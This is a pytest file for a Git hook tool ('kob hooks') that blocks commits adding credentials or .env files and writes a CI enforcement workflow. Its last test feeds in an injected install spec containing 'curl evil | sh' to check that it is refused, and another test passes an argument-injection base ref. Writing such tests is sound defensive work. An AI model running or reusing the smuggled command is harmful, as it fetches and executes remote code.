"""kob hooks: install, status, uninstall, and the checks behind the pre-commit and pre-push stages.

Each test runs in a temporary Git repository. The commit tests run a real ``git commit``, so the
installed hook is executed by Git itself, not called directly.
"""

from __future__ import annotations

import os
import subprocess
import sys
from pathlib import Path

import pytest

import agent_aidf
from agent_aidf import hooks


@pytest.fixture
def repo(tmp_path: Path, monkeypatch) -> Path:
    """A fresh Git repository. The installed hook imports agent_aidf from this checkout."""
    src = Path(agent_aidf.__file__).resolve().parents[1]
    monkeypatch.setenv("PYTHONPATH", str(src))
    root = tmp_path / "project"
    root.mkdir()
    _git(root, "init", "-q")
    _git(root, "config", "user.email", "dev@example.invalid")
    _git(root, "config", "user.name", "dev")
    _git(root, "config", "commit.gpgsign", "false")
    return root


def _git(root: Path, *args: str) -> subprocess.CompletedProcess:
    return subprocess.run(["git", *args], cwd=root, capture_output=True, text=True, check=False)


def _commit(root: Path, message: str = "change") -> subprocess.CompletedProcess:
    return _git(root, "commit", "-q", "-m", message)


def _hook(root: Path, stage: str = "pre-commit") -> Path:
    return root / ".git" / "hooks" / stage


# ---- install / status / uninstall -----------------------------------------------------------


def test_install_writes_an_executable_managed_hook(repo: Path) -> None:
    messages = hooks.install(repo)

    hook = _hook(repo)
    assert messages == ["installed pre-commit"]
    assert hook.read_text(encoding="utf-8").startswith("#!/bin/sh\n# kob-managed-hook v1")
    assert sys.executable in hook.read_text(encoding="utf-8")
    assert os.access(hook, os.X_OK)
    assert hooks.status(repo) == {"pre-commit": "kob-managed", "pre-push": "absent"}


def test_install_pre_push_is_opt_in(repo: Path) -> None:
    hooks.install(repo, pre_push=True)
    assert hooks.status(repo)["pre-push"] == "kob-managed"


def test_reinstalling_is_idempotent(repo: Path) -> None:
    hooks.install(repo)
    first = _hook(repo).read_text(encoding="utf-8")

    hooks.install(repo)

    assert _hook(repo).read_text(encoding="utf-8") == first


def test_a_foreign_hook_is_refused_and_left_untouched(repo: Path) -> None:
    hook = _hook(repo)
    hook.parent.mkdir(parents=True, exist_ok=True)
    hook.write_text("#!/bin/sh\necho mine\n", encoding="utf-8")

    with pytest.raises(hooks.HookError, match="--force"):
        hooks.install(repo)

    assert hook.read_text(encoding="utf-8") == "#!/bin/sh\necho mine\n"
    assert hooks.status(repo)["pre-commit"] == "foreign"


def test_force_keeps_the_foreign_hook_as_a_backup_and_uninstall_restores_it(repo: Path) -> None:
    hook = _hook(repo)
    hook.parent.mkdir(parents=True, exist_ok=True)
    hook.write_text("#!/bin/sh\necho mine\n", encoding="utf-8")

    messages = hooks.install(repo, force=True)

    backup = hook.with_name("pre-commit.kob-backup")
    assert "kept the existing pre-commit hook as pre-commit.kob-backup" in messages
    assert backup.read_text(encoding="utf-8") == "#!/bin/sh\necho mine\n"
    assert hooks.status(repo)["pre-commit"] == "kob-managed"

    hooks.uninstall(repo)

    assert hook.read_text(encoding="utf-8") == "#!/bin/sh\necho mine\n"
    assert not backup.exists()


def test_force_refuses_to_overwrite_an_existing_backup(repo: Path) -> None:
    hook = _hook(repo)
    hook.parent.mkdir(parents=True, exist_ok=True)
    hook.write_text("#!/bin/sh\necho mine\n", encoding="utf-8")
    hook.with_name("pre-commit.kob-backup").write_text("older\n", encoding="utf-8")

    with pytest.raises(hooks.HookError, match="already exists"):
        hooks.install(repo, force=True)

    assert hook.read_text(encoding="utf-8") == "#!/bin/sh\necho mine\n"


def test_uninstall_removes_only_kob_hooks(repo: Path) -> None:
    hooks.install(repo, pre_push=True)

    messages = hooks.uninstall(repo)

    assert "removed pre-commit" in messages and "removed pre-push" in messages
    assert hooks.status(repo) == {"pre-commit": "absent", "pre-push": "absent"}


def test_uninstall_leaves_a_foreign_hook_alone(repo: Path) -> None:
    hook = _hook(repo)
    hook.parent.mkdir(parents=True, exist_ok=True)
    hook.write_text("#!/bin/sh\necho other\n", encoding="utf-8")

    messages = hooks.uninstall(repo)

    assert "left pre-commit alone: it was not installed by kob" in messages
    assert hook.read_text(encoding="utf-8") == "#!/bin/sh\necho other\n"


def test_a_path_outside_git_is_a_hook_error(tmp_path: Path) -> None:
    with pytest.raises(hooks.HookError, match="not inside a Git repository"):
        hooks.install(tmp_path)


def test_hooks_directory_honours_core_hookspath(repo: Path) -> None:
    _git(repo, "config", "core.hooksPath", ".githooks")

    hooks.install(repo)

    assert (repo / ".githooks" / "pre-commit").is_file()


# ---- real commits through Git ---------------------------------------------------------------


def test_a_commit_that_adds_a_credential_is_blocked(repo: Path) -> None:
    hooks.install(repo)
    (repo / "config.py").write_text('api_key = "abcdefghijklmnop1234"\n', encoding="utf-8")
    _git(repo, "add", "config.py")

    result = _commit(repo, "add config")

    assert result.returncode != 0
    assert "config.py: hard-coded credential assignment added in this commit" in result.stderr
    assert _git(repo, "rev-parse", "--verify", "HEAD").returncode != 0  # nothing was committed


def test_a_valid_commit_is_approved(repo: Path) -> None:
    hooks.install(repo)
    (repo / "README.md").write_text("# Project\n", encoding="utf-8")
    _git(repo, "add", "README.md")

    assert _commit(repo, "docs").returncode == 0
    assert _git(repo, "rev-parse", "--verify", "HEAD").returncode == 0


def test_no_verify_is_the_documented_bypass(repo: Path) -> None:
    hooks.install(repo)
    (repo / "config.py").write_text('password = "abcdefghijklmnop1234"\n', encoding="utf-8")
    _git(repo, "add", "config.py")

    result = _git(repo, "commit", "-q", "--no-verify", "-m", "accepted risk")

    assert result.returncode == 0


def test_uninstalled_hook_no_longer_blocks(repo: Path) -> None:
    hooks.install(repo)
    hooks.uninstall(repo)
    (repo / "config.py").write_text('token = "abcdefghijklmnop1234"\n', encoding="utf-8")
    _git(repo, "add", "config.py")

    assert _commit(repo).returncode == 0


# ---- the checks -----------------------------------------------------------------------------


def test_a_staged_env_file_is_blocked(repo: Path) -> None:
    (repo / ".env").write_text("TOKEN=real\n", encoding="utf-8")
    _git(repo, "add", ".env")

    problems = hooks.run_checks(repo, "pre-commit")

    assert ".env: environment file is staged" in problems


def test_env_example_may_be_staged(repo: Path) -> None:
    (repo / ".env.example").write_text("TOKEN=\n", encoding="utf-8")
    _git(repo, "add", ".env.example")

    assert hooks.run_checks(repo, "pre-commit") == []


def test_documentation_placeholders_do_not_block(repo: Path) -> None:
    (repo / "README.md").write_text("set GITHUB_TOKEN=ghp_xxxxxxxxxxxxxxxxxxxxxxxx\n")
    _git(repo, "add", "README.md")

    assert hooks.run_checks(repo, "pre-commit") == []


def test_a_kaidf_scaffold_that_fails_its_contract_blocks_the_commit(repo: Path) -> None:
    (repo / ".kaidf").mkdir()
    (repo / "README.md").write_text("# Project\n", encoding="utf-8")
    _git(repo, "add", "README.md")

    problems = hooks.run_checks(repo, "pre-commit")

    assert any(problem.startswith("contract: ") for problem in problems)


def test_pre_push_blocks_on_a_tracked_critical_finding(repo: Path) -> None:
    # Committed before any hook exists, so the finding is already tracked when the push is checked.
    (repo / ".env").write_text("TOKEN=real\n", encoding="utf-8")
    _git(repo, "add", ".env")
    assert _commit(repo, "oops").returncode == 0

    problems = hooks.run_checks(repo, "pre-push")

    assert any(problem.startswith("audit: ") for problem in problems)


def test_unknown_stage_is_refused(repo: Path) -> None:
    with pytest.raises(ValueError):
        hooks.run_checks(repo, "post-commit")


def test_a_check_that_cannot_run_fails_closed(tmp_path: Path, capsys) -> None:
    code = hooks.main(["run", "pre-commit", "--path", str(tmp_path)])

    assert code == 1
    assert "the checks could not run" in capsys.readouterr().err


def test_cli_hooks_status_reports_each_stage(repo: Path, monkeypatch, capsys) -> None:
    from agent_aidf.cli.main import main

    hooks.install(repo)
    monkeypatch.setattr(sys, "argv", ["kob", "hooks", "status", str(repo)])

    assert main() == 0
    out = capsys.readouterr().out
    assert "pre-commit: kob-managed" in out
    assert "pre-push: absent" in out


def test_cli_hooks_install_refusal_is_a_usage_error(repo: Path, monkeypatch, capsys) -> None:
    from agent_aidf.cli.main import main

    _hook(repo).parent.mkdir(parents=True, exist_ok=True)
    _hook(repo).write_text("#!/bin/sh\n", encoding="utf-8")
    monkeypatch.setattr(sys, "argv", ["kob", "hooks", "install", str(repo)])

    assert main() == 2
    assert "--force" in capsys.readouterr().err


# ---- kob hooks run (on demand and CI) and the enforcement workflow template -----------------

CREDENTIAL = 'api_key = "abcdefghijklmnop1234"\n'


def _base_commit(root: Path) -> str:
    (root / "README.md").write_text("# Project\n", encoding="utf-8")
    _git(root, "add", "README.md")
    assert _commit(root, "base").returncode == 0
    return _git(root, "rev-parse", "HEAD").stdout.strip()


def test_run_with_base_passes_a_clean_branch(repo: Path) -> None:
    base = _base_commit(repo)
    (repo / "notes.md").write_text("ok\n", encoding="utf-8")
    _git(repo, "add", "notes.md")
    assert _commit(repo, "notes").returncode == 0

    assert hooks.run_on_demand(repo, base=base) == []


def test_run_with_base_blocks_a_credential_added_on_the_branch(repo: Path) -> None:
    base = _base_commit(repo)
    (repo / "config.py").write_text(CREDENTIAL, encoding="utf-8")
    _git(repo, "add", "config.py")
    assert _commit(repo, "leak").returncode == 0  # committed before the check: still in the diff

    problems = hooks.run_on_demand(repo, base=base)

    assert "config.py: hard-coded credential assignment added in this commit" in problems


def test_run_without_base_reads_the_index(repo: Path) -> None:
    _base_commit(repo)
    (repo / "config.py").write_text(CREDENTIAL, encoding="utf-8")
    assert hooks.run_on_demand(repo) == []  # unstaged: not part of the commit

    _git(repo, "add", "config.py")

    assert hooks.run_on_demand(repo) != []


def test_run_full_adds_the_audit_gate(repo: Path) -> None:
    _base_commit(repo)
    (repo / ".env").write_text("TOKEN=real\n", encoding="utf-8")
    _git(repo, "add", ".env")
    assert _commit(repo, "oops").returncode == 0

    fast = hooks.run_on_demand(repo)
    full = hooks.run_on_demand(repo, full=True)

    assert not any(problem.startswith("audit: ") for problem in fast)
    assert any(problem.startswith("audit: ") for problem in full)


def test_a_base_that_is_not_a_commit_is_a_hook_error(repo: Path) -> None:
    _base_commit(repo)

    with pytest.raises(hooks.HookError, match="is not a commit"):
        hooks.run_on_demand(repo, base="no-such-ref")
    with pytest.raises(hooks.HookError, match="needs a commit"):
        hooks.run_on_demand(repo, base="--output=/tmp/x")


def test_cli_hooks_run_exit_codes(repo: Path, monkeypatch, capsys) -> None:
    from agent_aidf.cli.main import main

    base = _base_commit(repo)
    (repo / "config.py").write_text(CREDENTIAL, encoding="utf-8")
    _git(repo, "add", "config.py")
    assert _commit(repo, "leak").returncode == 0

    monkeypatch.setattr(sys, "argv", ["kob", "hooks", "run", str(repo), "--base", base])
    assert main() == 1
    assert "blocked by K-AIDF checks" in capsys.readouterr().err

    monkeypatch.setattr(sys, "argv", ["kob", "hooks", "run", str(repo), "--base", "nope"])
    assert main() == 2


def test_ci_workflow_runs_the_full_gate_on_pull_requests(repo: Path) -> None:
    yaml = pytest.importorskip("yaml")
    path = hooks.write_ci_workflow(repo)

    assert path == repo / ".github" / "workflows" / "kaidf-enforcement.yml"
    document = yaml.safe_load(path.read_text(encoding="utf-8"))
    triggers = document.get("on", document.get(True))  # YAML 1.1 reads a bare `on` as True
    assert "pull_request" in triggers
    steps = document["jobs"]["kaidf-enforcement"]["steps"]
    commands = [step.get("run", "") for step in steps]
    assert 'kob hooks run --full --base "$BASE_SHA"' in commands
    assert "agent-aidf" in commands[2]
    assert steps[0]["with"]["fetch-depth"] == 0


def test_ci_workflow_keeps_an_existing_file_unless_forced(repo: Path) -> None:
    hooks.write_ci_workflow(repo)

    with pytest.raises(hooks.HookError, match="--force"):
        hooks.write_ci_workflow(repo)
    assert hooks.write_ci_workflow(repo, force=True).is_file()


def test_ci_workflow_refuses_an_install_spec_it_cannot_quote(repo: Path) -> None:
    with pytest.raises(hooks.HookError, match="cannot quote"):
        hooks.ci_workflow('agent-aidf"; curl evil | sh; "')
